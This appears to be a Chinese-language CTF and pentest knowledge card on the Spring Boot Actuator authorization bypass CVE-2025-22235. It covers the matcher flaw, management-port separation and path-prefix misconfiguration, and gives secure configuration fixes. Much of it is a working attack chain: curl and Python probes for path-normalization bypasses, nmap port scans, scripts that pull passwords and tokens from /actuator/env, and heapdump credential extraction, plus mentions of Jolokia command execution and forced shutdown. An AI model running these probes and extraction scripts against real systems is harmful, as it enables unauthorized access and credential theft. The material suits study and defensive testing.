---
title: Spring Boot Actuator 鉴权绕过（CVE-2025-22235）
categories: ["web"]
topics: ["Spring Boot Actuator", "EndpointRequest.to 匹配器缺陷", "Spring Security 6 authorizationManager", "管理端口分离"]
signals: ["actuator", "EndpointRequest.to", "management.endpoints.web.exposure", "authorizationManager", "CVE-2025-22235"]
load_when: 目标为 Spring Boot 应用且存在 /actuator 前缀、403/401 分布异常、管理端点鉴权疑似被绕过时
---

# Spring Boot Actuator 鉴权绕过（CVE-2025-22235）

> **适用版本**：Spring Boot <= 2.7.24；3.x <= 3.3.x 早期（修复于 3.3.11 / 3.4.5；2.7.x 分支视 OSS 支持窗口而定，需核实）
> **最后更新**：2026-12-06
> **覆盖**：CVE-2025-22235 的成因、Spring Security 6 配置形态、管理端口分离场景、路径前缀误配、检测与利用链
> **参考**：Spring Security Advisory、Spring Boot Release Notes、Spring Security 参考文档（EndpointRequest、SecurityFilterChain）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`GET /actuator` 或 `GET /actuator/health` 返回 200 且无认证跳转，而业务接口 `/api/*` 正常返回 401，说明 actuator 的 matcher 没有覆盖到实际路径。

5 分钟命令清单：

```bash
# 1. 指纹：Spring Boot 常见错误页 / 响应头
curl -sS -D - -o /dev/null http://TARGET/actuator | head -30

# 2. 枚举常用端点（未暴露时同样要试，因为缺陷正是「未暴露时生成错误匹配器」）
for e in health info env beans configprops mappings heapdump threaddump loggers sessions httptrace metrics caches; do
  code=$(curl -sS -o /dev/null -w '%{http_code}' http://TARGET/actuator/$e)
  echo "$e -> $code"
done

# 3. 管理端口分离：常见 8081 / 9090 / 8090
for p in 8081 8090 9090 10000; do
  curl -sS -m 3 -o /dev/null -w "$p %{http_code}\n" http://TARGET:$p/actuator/health
done

# 4. 路径前缀误配排查
for path in /actuator /manage /management /admin/actuator /actuator/../actuator; do
  curl -sS -o /dev/null -w "$path %{http_code}\n" http://TARGET$path
done
```

| 现象 | 推断 |
| --- | --- |
| `/actuator/env` 返回 200 明文 | 完全未鉴权或 matcher 失效，可直接读配置 |
| `/actuator` 返回 404 但 `/actuator/health` 返回 200 | 端点已暴露，只是 index 未开，鉴权判断要看具体端点 |
| 主端口 404、管理端口 200 | 管理端口分离，需扫旁路端口 |
| 业务接口 401、actuator 401 但 `/actuator/health` 200 | health 被 `permitAll` 白名单，属正常配置，不代表缺陷 |
| `/actuator` 全部 403，但 `/%61ctuator/env` 200 | 路径规范化差异，非本 CVE，属于额外绕过面 |
| actuator 端点全部 404 但 heapdump 可下 | `exposure.include` 只放开了部分端点，注意逐个探 |

补充判定：如果应用使用 Spring Boot 2.7.x + Spring Security 5.7/6.x 的 `authorizeHttpRequests`，且代码中写了 `EndpointRequest.to(HealthEndpoint.class).permitAll()` 而其他端点靠 `anyRequest().authenticated()` 兜底，则命中 CVE-2025-22235 的经典形态。

## 核心知识点

### 1. 缺陷根因：未暴露端点返回「永不匹配」而非「永不放过」

`EndpointRequest.to(...)` 的语义是把一个 **actuator 端点** 映射成一个 `RequestMatcher`。实现上它依赖端点是否已经注册到 `WebEndpointDiscoverer` / `EndpointMapping` 中，用端点的 `getPath()` 生成匹配路径。

当端点因为 `management.endpoints.web.exposure.include` 未包含该端点（或 `exposure.exclude` 排除了它）而 **没有被暴露** 时，内部拿到的 path 前缀为空，生成出来的 matcher 变成一个匹配不到任何请求的空 matcher。

问题在于：很多配置的写法是「先 permitAll 白名单，再 `anyRequest().authenticated()` 兜底」。这本来安全，因为未暴露端点根本访问不到。但一旦同时存在：

- `exposure.include=*`（全量暴露，或至少暴露了该端点）；
- 而 `EndpointRequest.to(XxxEndpoint.class).permitAll()` 因某种原因失效；

或者反过来：**permitAll 时端点未暴露，matcher 退化为空 -> 白名单没生效**，随后该端点被其他机制（例如默认 `health` 暴露、或 `management.endpoints.web.base-path` 调整）访问到，就形成绕过。

更直白的利用面是：`EndpointRequest.toAnyEndpoint()` 在「没有任何端点暴露」时生成空 matcher，导致 `authorizeHttpRequests` 链上的规则整段失效，落在 `anyRequest().permitAll()` 或默认放行的分支里。

安全结论（需实测确认具体小版本行为）：**只要 actuator 端点集合在启动后动态变化（暴露开关、条件装配、多 profile），EndpointRequest 生成的 matcher 就不再可靠**，必须改用显式路径匹配。

### 2. Spring Security 6 的 authorizationManager 配置形态

Spring Security 6 移除了 `WebSecurityConfigurerAdapter`，统一用 `SecurityFilterChain` + `authorizeHttpRequests`（内部是 `AuthorizationManager`）。典型写法：

```java
@Bean
SecurityFilterChain chain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(auth -> auth
        .requestMatchers("/actuator/health").permitAll()
        .requestMatchers(EndpointRequest.to(HealthEndpoint.class)).permitAll()
        .requestMatchers(EndpointRequest.toAnyEndpoint()).hasRole("ADMIN")
        .anyRequest().authenticated()
    );
    return http.build();
}
```

风险点：
- `EndpointRequest.to(...)` 与 `toAnyEndpoint()` 都依赖运行时端点探测结果，是「动态 matcher」；
- `AuthorizationManager` 在 `RequestMatcherDelegatingAuthorizationManager` 中做短路匹配，**第一条命中的规则生效**，顺序敏感；
- 若某条动态 matcher 退化为空，其后所有规则对 actuator 路径的覆盖都可能被跳过。

安全的替代写法（推荐、也是修复建议）：

```java
http.authorizeHttpRequests(auth -> auth
    .requestMatchers("/actuator/health", "/actuator/health/**").permitAll()
    .requestMatchers("/actuator/**").hasRole("ADMIN")
    .anyRequest().authenticated()
);
```

即：**用固定字符串路径替代 EndpointRequest 的动态匹配**，并让 `anyRequest()` 兜底为 `authenticated()` 或 `denyAll()`。

### 3. 管理端口与主端口分离

```yaml
management:
  server:
    port: 8081
    address: 127.0.0.1
  endpoints:
    web:
      base-path: /actuator
      exposure:
        include: health,info
```

要点：
- 分离后 actuator 走 **独立 Servlet 容器**（`ManagementContextAutoConfiguration`），主应用的 `SecurityFilterChain` 默认 **不作用于管理端口**（Spring Boot 3.x 起管理端口有自己的 security 链）；
- 因此「主端口有鉴权、管理端口裸奔」是极常见的实战配置；
- 若管理端口 `address` 未绑定 127.0.0.1，则可从外网直连，绕过业务侧全部鉴权；
- 扫描时管理端口常出现在 8081、9090、10000，也可能是随机端口（`port: 0`，看启动日志或 `/actuator` 的 links）。

### 4. `/actuator` 路径前缀误配

三种常见误配：

| 配置 | 实际路径 | 误判风险 |
| --- | --- | --- |
| `base-path: /actuator`（默认） | `/actuator/env` | 正常 |
| `base-path: /` | `/env` | 白名单写 `/actuator/**` 完全失效，端点裸奔 |
| `base-path: /manage` + 白名单写 `/actuator/**` | `/manage/env` | 同上，白名单成摆设 |

另外 `management.endpoints.web.base-path` 与 `server.servlet.context-path` 会拼接：`/app` + `/actuator` => `/app/actuator/env`，白名单若不写 context-path 前缀即失效。

### 5. 检测：从响应差异反推 matcher 是否失效

不要只看 200/403，要看 **同一端点在不同路径写法下的一致性**：

```bash
# 对比 4 种写法，若结果不一致 -> 存在路径规范化或 matcher 缺陷
for p in "/actuator/env" "/actuator/env/" "//actuator/env" "/actuator/./env" "/ACTUATOR/env"; do
  printf "%-22s %s\n" "$p" "$(curl -sS -o /dev/null -w '%{http_code}' --path-as-is "http://TARGET$p")"
done
```

若 `/actuator/env` 403 而 `/actuator/env/` 或 `/actuator/./env` 返回 200，说明鉴权规则用的是精确匹配而 Tomcat 做了路径归一化 —— 与 CVE-2025-22235 同源（matcher 覆盖面不足），可直接利用。

### 6. 利用面：拿到 actuator 之后做什么

- `/actuator/env`：读 `spring.datasource.password`、`spring.cloud.config.*`、`spring.security.user.password`
- `/actuator/heapdump`：下载 hprof，用 `jhat`/`MAT`/`strings` 提凭据（含明文 token）
- `/actuator/configprops`、`/actuator/beans`：摸清 Bean 与配置结构，找 `@ConfigurationProperties` 中的密钥
- `/actuator/mappings`：全量路由泄露，找未授权内部接口
- `/actuator/loggers`：`POST` 修改日志级别到 TRACE，辅助信息收集
- `/actuator/shutdown`：若开启且无鉴权，直接停服（CTF 中一般不用）

`/actuator/env` 的写操作（`POST /actuator/env` 改属性）在 Spring Boot 2.2+ 默认关闭，需核实目标版本。

## 攻击链与解题流程

### Step 1 指纹与端点发现

**目的**：确认 Spring Boot 版本与 actuator 可见范围。
**命令**：

```bash
curl -sS -D - http://TARGET/actuator | head -20
curl -sS http://TARGET/actuator/health
curl -sS http://TARGET/actuator/mappings -o mappings.json -w '%{http_code}\n'
```

**前提**：目标端口可达。
**失败分支**：全 404 -> 尝试 `base-path` 变体（`/manage`、`/management`、`/`）与 context-path 拼接；仍 404 -> 转扫管理端口。

### Step 2 判定鉴权链形态

**目的**：区分「未暴露」「已暴露但鉴权」「已暴露且裸奔」。
**命令**：

```bash
for e in env health beans configprops heapdump threaddump mappings loggers; do
  echo "== $e =="
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' http://TARGET/actuator/$e
done
```

**前提**：目标返回体大小可观测。
**失败分支**：全部 401 且带 `WWW-Authenticate: Basic` -> 转弱口令/默认口令（`user`/启动日志密码）；全部 403 -> 尝试 Step 3 的路径变体。

### Step 3 路径变体绕过（matcher 覆盖不足）

**目的**：利用 matcher 精确匹配 + 容器归一化的差异。
**命令**：

```bash
python3 - <<'PY'
import requests
base="http://TARGET"
paths=["/actuator/env","/actuator/env/","//actuator/env","/actuator/./env",
       "/actuator/%65nv","/actuator/env%2f","/actuator/env;.css","/ACTUATOR/env"]
for p in paths:
    try:
        r=requests.get(base+p,timeout=5,allow_redirects=False)
        print(f"{r.status_code:3d} {len(r.content):6d} {p}")
    except Exception as e:
        print("ERR",p,e)
PY
```

**前提**：目标后端为 Tomcat/Jetty，且鉴权在 Servlet Filter 层。
**失败分支**：全部一致 -> matcher 未退化，转 Step 4 端口维度。

### Step 4 管理端口横向

**目的**：主端口受保护时从管理端口进入。
**命令**：

```bash
nmap -Pn -p 8080,8081,8090,9090,10000,10001 TARGET
for p in 8081 8090 9090; do
  curl -sS -m 3 -o /dev/null -w "$p %{http_code}\n" http://TARGET:$p/actuator/env
done
```

**前提**：管理端口对攻击者网络可达。
**失败分支**：连接拒绝 -> 需要 SSRF 或内网跳板；返回 403 -> 管理端口自带 security 链，转 Step 3 变体。

### Step 5 凭据窃取与横向

**目的**：从 actuator 提取可用凭据。
**命令**：

```bash
# env 里的敏感键
curl -sS http://TARGET/actuator/env | python3 -c "
import json,sys,re
d=json.load(sys.stdin)
def walk(o,pre=''):
    if isinstance(o,dict):
        for k,v in o.items(): walk(v,pre+'/'+k)
    elif isinstance(o,list):
        for i,v in enumerate(o): walk(v,pre+f'[{i}]')
    else:
        if re.search(r'pass|secret|key|token|pwd',pre,re.I): print(pre,'=',o)
walk(d)"
# heapdump 提凭据
curl -sS -o heap.hprof http://TARGET/actuator/heapdump
strings -n 8 heap.hprof | grep -Ei 'password|jdbc:|secret|token' | head -50
```

**前提**：`env`/`heapdump` 端点已暴露。
**失败分支**：env 返回 `******`（sensitive 掩码）-> 用 heapdump 或 configprops 交叉取证；heapdump 404 -> 尝试 `threaddump`、`logfile`、`httptrace`。

## 常见变体与绕过

1. **`toAnyEndpoint()` 全量白名单**：写成 `EndpointRequest.toAnyEndpoint().permitAll()`，在端点集合变化时 matcher 变化，容易出现「本意是限制，实际是放行」或反之。
2. **`EndpointRequest.toLinks()`**：只限制 `/actuator` 索引页，不限制具体端点，索引页 403 但 `/actuator/env` 200。
3. **`ManagementWebSecurityAutoConfiguration` 默认链**：只保护 `/actuator/**` 且只允许 `health` 匿名，其余要求认证；若自定义链 `@Order` 更靠前且写错，默认链被完全覆盖。
4. **多 `SecurityFilterChain` 顺序**：`@Order(1)` 的链只覆盖 `/api/**`，`@Order(2)` 的链覆盖 `/**`，actuator 落在第 2 条链上，若第 2 条是 `permitAll` 即裸奔。
5. **`management.endpoints.web.cors` 与 CSRF**：actuator `POST`（`loggers`、`shutdown`）在 Spring Security 6 下受 CSRF 保护，若 `csrf.ignoringRequestMatchers("/actuator/**")` 又误配，可跨站触发。
6. **Actuator over JMX**：`management.endpoints.jmx.exposure.include=*` 配合 Jolokia（`/jolokia/exec`）可 RCE，属另一条链，但与 actuator 暴露强相关。
7. **Spring Boot Admin**：`/instances` 聚合多实例 actuator，常无鉴权，等于放大版入口。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | >= 7.86（需 `--path-as-is`） | 路径变体探测 |
| python3 + requests | >= 2.28 | 批量探测与差异比对 |
| nmap | >= 7.94 | 管理端口发现 |
| jhat / Eclipse MAT | 任意 | heapdump 分析 |
| spring-boot-actuator-probe（自写） | — | 端点枚举与状态矩阵 |

### 模板 A：actuator 状态矩阵探测

```python
#!/usr/bin/env python3
# 用法: python3 probe.py http://target:8080
import sys, requests, json
base = sys.argv[1].rstrip("/")
ENDPOINTS = ["", "health", "info", "env", "beans", "configprops", "mappings",
             "heapdump", "threaddump", "loggers", "sessions", "httptrace",
             "metrics", "caches", "conditions", "quartz", "scheduledtasks"]
VARIANTS = ["/actuator/{e}", "/actuator/{e}/", "//actuator/{e}",
            "/actuator/./{e}", "/manage/{e}", "/{e}"]
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0 actuator-probe"
rows = []
for e in ENDPOINTS:
    for v in VARIANTS:
        url = base + v.format(e=e)
        try:
            r = s.get(url, timeout=5, allow_redirects=False)
        except Exception:
            continue
        if r.status_code in (200, 401, 403, 500):
            rows.append((r.status_code, len(r.content), url))
for code, size, url in sorted(rows):
    mark = "  <== HIT" if code == 200 and size > 0 else ""
    print(f"{code:3d} {size:7d} {url}{mark}")
json.dump([{"code": c, "size": n, "url": u} for c, n, u in rows],
          open("actuator_matrix.json", "w"), indent=2)
```

### 模板 B：env 敏感项提取

```bash
#!/usr/bin/env bash
# 用法: ./envdump.sh http://target:8080
set -euo pipefail
BASE="${1%/}"
curl -sS "$BASE/actuator/env" -o env.json
python3 - <<'PY'
import json, re
d = json.load(open("env.json"))
pat = re.compile(r"pass|secret|key|token|credential|jdbc|redis|mongo", re.I)
def walk(o, pre=""):
    if isinstance(o, dict):
        for k, v in o.items():
            walk(v, f"{pre}/{k}")
    elif isinstance(o, list):
        for i, v in enumerate(o):
            walk(v, f"{pre}[{i}]")
    elif o is not None and pat.search(pre):
        print(f"{pre} = {o}")
walk(d)
PY
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `/actuator/health` 200 当成全端点裸奔 | health 常被默认 `permitAll` | 逐个探 `/env`、`/heapdump`，看是否同样 200 |
| 忽略管理端口分离 | 主端口全 404，误判无 actuator | `nmap -p 8081,8090,9090`，或看启动日志 `Tomcat started on port` |
| 只看 403 不看响应体 | 403 页面可能是自定义错误页，实际端点可达 | `curl -sS -D -` 看 `Content-Type` 与 `Server`，比对 body 长度 |
| 误信 `__` 前缀为唯一绕过 | `//actuator` 在部分容器被 400 | 用 `--path-as-is` 保留原始路径，避免客户端归一化 |
| 版本判断靠 banner | Spring Boot 默认不返回版本 | 用 `/actuator/info`、错误页 `Whitelabel Error Page`、依赖泄露（`/v2/api-docs`）交叉判断 |
| 在 3.3.11+ 上仍套用本 CVE | 修复后 matcher 行为改变 | 先确认版本：`EndpointRequest` 修复后对未暴露端点不生成 matcher，需实测 |
| 忽略 context-path | 请求打到错误前缀 | 试 `/app/actuator/env`、`/api/actuator/env` |

## 进阶方向

- **Jolokia + JMX**：`/actuator/jolokia` 暴露后通过 `exec` 调用 `java.lang.Runtime` 执行命令（Spring Boot 1.x/2.0 时代经典，3.x 需额外依赖）。
- **`/actuator/loggers` 的 TRACE 注入**：把 `org.springframework.security` 调到 TRACE，观察鉴权决策日志，反推 matcher 命中情况（CTF 中可用于验证绕过是否真实生效）。
- **Spring Cloud Gateway actuator**：`/actuator/gateway/routes` 可读全量路由，配合 `POST /actuator/gateway/refresh` 触发重载，见 CVE-2025-41235/41253 相关打法。
- **Actuator 与 `spring.security.oauth2` 混用**：资源服务器链 + actuator 链共存时 `@Order` 错位，常出现「带 token 反而 403、不带 token 200」的怪现象。
- **heapdump 的 OQL 查询**：MAT 的 `SELECT * FROM java.lang.String s WHERE s.value.length > 20` 快速捞出密钥。
- **修复验证**：升级到 3.3.11/3.4.5 后，确认 `EndpointRequest.to(未暴露端点)` 不再产生空 matcher，可用单元测试断言 `matcher.matches(request) == false`。

## 参考来源

1. Spring Security Advisory — CVE-2025-22235 — https://spring.io/security/cve-2025-22235（访问于 2026-12-06）
2. Spring Boot 3.4.5 Release Notes — https://github.com/spring-projects/spring-boot/releases/tag/v3.4.5（访问于 2026-12-06）
3. Spring Boot 3.3.11 Release Notes — https://github.com/spring-projects/spring-boot/releases/tag/v3.3.11（访问于 2026-12-06）
4. Spring Security Reference — Authorize HttpServletRequests — https://docs.spring.io/spring-security/reference/servlet/authorization/authorize-http-requests.html（访问于 2026-12-06）
5. Spring Boot Reference — Endpoints (Actuator) — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
6. Spring Boot Reference — Monitoring and Management over HTTP — https://docs.spring.io/spring-boot/reference/actuator/monitoring.html（访问于 2026-12-06）
7. NVD — CVE-2025-22235 — https://nvd.nist.gov/vuln/detail/CVE-2025-22235（访问于 2026-12-06）
8. Spring Security Javadoc — EndpointRequest — https://docs.spring.io/spring-security/site/docs/current/api/org/springframework/security/web/util/matcher/EndpointRequest.html（访问于 2026-12-06）
9. Spring Boot Actuator 安全配置最佳实践 — https://spring.io/guides/topical/spring-security（访问于 2026-12-06）
